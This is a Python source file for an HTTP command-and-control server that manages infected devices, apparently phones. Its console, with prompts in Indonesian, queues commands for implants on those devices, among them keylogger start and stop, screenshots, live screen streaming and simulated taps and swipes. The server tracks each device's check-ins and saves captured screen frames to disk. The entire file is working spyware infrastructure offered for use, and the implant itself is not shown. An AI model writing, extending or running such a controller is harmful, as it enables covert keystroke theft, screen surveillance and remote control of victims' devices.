#!/usr/bin/env python3
# =============================================================================
# c2.py — HTTP C2 Listener + CLI Prompt + Device Monitor
# =============================================================================

import json
import os
import threading
import time
from datetime import datetime
from http.server import BaseHTTPRequestHandler, HTTPServer
from colorama import Fore, Style, init

init(autoreset=True)

HOST = "0.0.0.0"
PORT = 4444
LOG_FILE = "http_listener.log"
FRAME_DIR = "frames"

HEARTBEAT_TIMEOUT = 60

request_count = 0
frame_count = 0
pending_cmd = []
cmd_lock = threading.Lock()

devices = {}
devices_lock = threading.Lock()

os.makedirs(FRAME_DIR, exist_ok=True)

PROMPT = Fore.GREEN + "c2 > " + Style.RESET_ALL


def now_iso():
    return datetime.now().astimezone().isoformat(timespec="seconds")


def write_log(content):
    with open(LOG_FILE, "a", encoding="utf-8") as f:
        f.write(content + "\n")


def banner():
    print(Fore.CYAN + r"""
 _   _ _____ _____ ____    _     ___ ____ _____ _____ _   _
| | | |_   _|_   _|  _ \  | |   |_ _/ ___|_   _| ____| \ | |
| |_| | | |   | | | |_) | | |    | |\___ \ | | |  _| |  \| |
|  _  | | |   | | |  __/  | |___ | | ___) || | | |___| |\  |
|_| |_| |_|   |_| |_|    |_____|___|____/ |_| |_____|_| \_|

            C2 HTTP LISTENER + CLI + DEVICE MONITOR
    """ + Style.RESET_ALL)

    print(Fore.GREEN + f"[+] Listening      : http://{HOST}:{PORT}")
    print(Fore.GREEN + f"[+] Log file       : {LOG_FILE}")
    print(Fore.GREEN + f"[+] Frame dir      : {FRAME_DIR}/")
    print(Fore.YELLOW + f"[+] Heartbeat timeout: {HEARTBEAT_TIMEOUT}s")
    print(Fore.YELLOW + "[+] Endpoints      : /log  /frame  /cmd  /ping")
    print(Fore.CYAN  + "\n[CLI] Ketik 'help' untuk daftar perintah.\n")


def print_help():
    print(Fore.CYAN + """
Perintah CLI:
  devices                         -> tampilkan tabel device terhubung
  screenshot                      -> minta 1x screenshot
  stream_start                    -> mulai stream layar
  stream_stop                     -> stop stream layar
  keylog_start                    -> aktifkan keylogger
  keylog_stop                     -> matikan keylogger
  tap X Y                         -> simulasi tap
  swipe X1 Y1 X2 Y2 MS            -> simulasi swipe
  help                            -> tampilkan bantuan ini
  clear                           -> bersihkan layar
  exit / quit                     -> keluar
""" + Style.RESET_ALL)


def _fingerprint_from_headers(headers, ip):
    ua = headers.get("User-Agent", "Unknown")
    dev_id = headers.get("X-Device-ID", "")
    return f"{ip}|{dev_id or ua}"


def touch_device(ip, headers, path):
    fp = _fingerprint_from_headers(headers, ip)
    ts = now_iso()
    with devices_lock:
        info = devices.get(fp)
        is_new = info is None
        if is_new:
            info = {
                "fingerprint": fp,
                "ip": ip,
                "user_agent": headers.get("User-Agent", "Unknown"),
                "device_id": headers.get("X-Device-ID", "-"),
                "first_seen": ts,
                "last_seen": ts,
                "requests": 0,
                "paths": set(),
                "frames": 0,
            }
            devices[fp] = info
        info["last_seen"] = ts
        info["requests"] += 1
        info["paths"].add(path.split("?")[0])
        return is_new, info


def mark_device_frame(ip):
    with devices_lock:
        for fp, info in devices.items():
            if info["ip"] == ip:
                info["frames"] += 1


def device_status(info):
    try:
        last = datetime.fromisoformat(info["last_seen"])
        age = (datetime.now().astimezone() - last).total_seconds()
        if age <= HEARTBEAT_TIMEOUT:
            return "ONLINE", age
        return "OFFLINE", age
    except Exception:
        return "UNKNOWN", -1


def print_device_connected(info, is_new):
    tag = "NEW DEVICE CONNECTED" if is_new else "DEVICE CHECK-IN"
    color = Fore.MAGENTA if is_new else Fore.BLUE
    bar = "=" * 65
    print(color + f"\n{bar}")
    print(color + f"[{tag}]")
    print(color + f"  IP            : {info['ip']}")
    print(color + f"  Device ID     : {info['device_id']}")
    print(color + f"  User-Agent    : {info['user_agent']}")
    print(color + f"  First seen    : {info['first_seen']}")
    print(color + f"  Last seen     : {info['last_seen']}")
    print(color + f"  Total reqs    : {info['requests']}")
    print(color + f"  Endpoints hit : {sorted(info['paths'])}")
    print(color + bar + Style.RESET_ALL)

    write_log(
        f"[{now_iso()}] {tag}: ip={info['ip']} device_id={info['device_id']} "
        f"ua={info['user_agent']} reqs={info['requests']}"
    )


def render_devices_table():
    with devices_lock:
        if not devices:
            print(Fore.YELLOW + "\n[!] Belum ada device yang terhubung.\n")
            return

        print(Fore.CYAN + "\n" + "=" * 95)
        print(Fore.CYAN + f"{'STATUS':<9}{'IP':<17}{'DEVICE-ID':<16}"
                          f"{'REQS':<7}{'FRAMES':<8}{'LAST SEEN':<22}")
        print(Fore.CYAN + "-" * 95)

        for fp, info in devices.items():
            status, age = device_status(info)
            if status == "ONLINE":
                scolor = Fore.GREEN
            elif status == "OFFLINE":
                scolor = Fore.RED
            else:
                scolor = Fore.YELLOW

            age_str = f"{int(age)}s ago" if age >= 0 else "?"
            print(scolor + f"{status:<9}" +
                  Fore.WHITE + f"{info['ip']:<17}"
                              f"{(info['device_id'] or '-')[:15]:<16}"
                              f"{info['requests']:<7}"
                              f"{info['frames']:<8}"
                              f"{info['last_seen']:<22}" +
                  Fore.CYAN + f" ({age_str})")

        print(Fore.CYAN + "=" * 95 + Style.RESET_ALL + "\n")


def heartbeat_monitor():
    while True:
        time.sleep(5)
        with devices_lock:
            snapshot = list(devices.values())
        for info in snapshot:
            status, age = device_status(info)
            prev = info.get("_last_status")
            if prev == "ONLINE" and status == "OFFLINE":
                print(Fore.RED + f"\n[!] DEVICE DISCONNECTED: {info['ip']} "
                                 f"(no traffic for {int(age)}s)")
                write_log(f"[{now_iso()}] DEVICE DISCONNECTED: {info['ip']}")
            info["_last_status"] = status


class HTTPListener(BaseHTTPRequestHandler):

    def _read_body(self):
        length = int(self.headers.get("Content-Length", 0))
        if length > 5 * 1024 * 1024:
            self.send_error(413, "Payload too large")
            return None
        return self.rfile.read(length)

    def _send_json(self, obj, status=200):
        body = json.dumps(obj).encode("utf-8")
        self.send_response(status)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def _handle_frame(self, raw):
        global frame_count
        frame_count += 1
        ts = datetime.now().strftime("%Y%m%d_%H%M%S_%f")
        fn = os.path.join(FRAME_DIR, f"frame_{frame_count:05d}_{ts}.jpg")
        with open(fn, "wb") as f:
            f.write(raw)
        mark_device_frame(self.client_address[0])
        size_kb = len(raw) / 1024
        print(Fore.MAGENTA + f"\n[FRAME #{frame_count}] {fn} ({size_kb:.1f} KB)")
        write_log(f"[{now_iso()}] FRAME #{frame_count} {fn} ({size_kb:.1f} KB)")
        self._send_json({"status": "frame_received", "index": frame_count})

    def _handle_cmd_get(self):
        with cmd_lock:
            cmd = pending_cmd.pop(0) if pending_cmd else None
        self._send_json({"cmd": cmd})

    def _handle_cmd_post(self, raw):
        try:
            data = json.loads(raw.decode("utf-8", errors="replace"))
            cmd = data.get("cmd")
            if not cmd:
                self._send_json({"status": "error", "msg": "missing cmd"}, 400)
                return
            with cmd_lock:
                pending_cmd.append(cmd)
            print(Fore.YELLOW + f"\n[CMD QUEUED] {cmd}")
            write_log(f"[{now_iso()}] CMD QUEUED: {cmd}")
            self._send_json({"status": "queued", "cmd": cmd})
        except Exception as e:
            self._send_json({"status": "error", "msg": str(e)}, 400)

    def _handle_ping(self):
        info = self._track()
        self._send_json({"status": "pong", "server_time": now_iso(),
                         "device_id": info["device_id"]})

    def _track(self):
        ip = self.client_address[0]
        path = self.path.split("?")[0]
        is_new, info = touch_device(ip, self.headers, path)
        if is_new:
            print_device_connected(info, is_new=True)
        else:
            prev = info.get("_last_status")
            if prev == "OFFLINE":
                print_device_connected(info, is_new=False)
        info["_last_status"] = "ONLINE"
        return info

    def process_request(self):
        global request_count
        request_count += 1

        raw = self._read_body()
        if raw is None:
            return

        info = self._track()

        if self.path.startswith("/frame"):
            self._handle_frame(raw)
            return
        if self.path.startswith("/cmd"):
            if self.command == "GET":
                self._handle_cmd_get()
            else:
                self._handle_cmd_post(raw)
            return
        if self.path.startswith("/ping"):
            self._handle_ping()
            return

        timestamp = now_iso()
        client_ip = self.client_address[0]
        user_agent = self.headers.get("User-Agent", "Unknown")
        data = raw.decode("utf-8", errors="replace")

        output = [
            f"[{timestamp}]",
            f"Request #{request_count}",
            f"Client     : {client_ip}",
            f"Method     : {self.command}",
            f"Path       : {self.path}",
            f"User-Agent : {user_agent}",
            f"Content-Type: {self.headers.get('Content-Type', 'Unknown')}",
            "Payload:"
        ]

        try:
            parsed = json.loads(data)
            payload = json.dumps(parsed, indent=4, ensure_ascii=False)
        except (json.JSONDecodeError, TypeError):
            payload = data if data else "(Empty payload)"

        output.append(payload)
        separator = "=" * 65
        log_entry = "\n".join(output)

        print(Fore.CYAN + f"\n{separator}")
        print(Fore.GREEN + f"[+] REQUEST #{request_count}")
        print(Fore.WHITE + log_entry)
        print(Fore.CYAN + separator)

        write_log(log_entry + "\n" + separator)
        self._send_json({"status": "received"})

    def do_POST(self):
        self.process_request()

    def do_GET(self):
        self.process_request()

    def log_message(self, *args):
        pass


def cli_prompt_loop():
    time.sleep(1.0)
    while True:
        try:
            line = input(PROMPT)
            cmd = line.strip()
            if not cmd:
                continue

            low = cmd.lower()

            if low == "help":
                print_help()
                continue
            if low == "devices":
                render_devices_table()
                continue
            if low == "clear":
                os.system("cls" if os.name == "nt" else "clear")
                banner()
                continue
            if low in ("exit", "quit"):
                print(Fore.YELLOW + "[!] Keluar...")
                os._exit(0)

            with cmd_lock:
                pending_cmd.append(cmd)
            print(Fore.YELLOW + f"[CMD QUEUED from CLI] {cmd}")
            write_log(f"[{now_iso()}] CMD QUEUED (CLI): {cmd}")
        except (EOFError, KeyboardInterrupt):
            print(Fore.YELLOW + "\n[!] CLI loop berhenti.")
            os._exit(0)


if __name__ == "__main__":
    banner()
    threading.Thread(target=cli_prompt_loop, daemon=True).start()
    threading.Thread(target=heartbeat_monitor, daemon=True).start()

    try:
        server = HTTPServer((HOST, PORT), HTTPListener)
        server.serve_forever()
    except KeyboardInterrupt:
        print(Fore.YELLOW + "\n\n[!] Listener stopped by user.")
    except OSError as e:
        print(Fore.RED + f"\n[-] Server error: {e}")
    finally:
        if "server" in locals():
            server.server_close()
        print(Fore.GREEN + "[+] Server closed.")
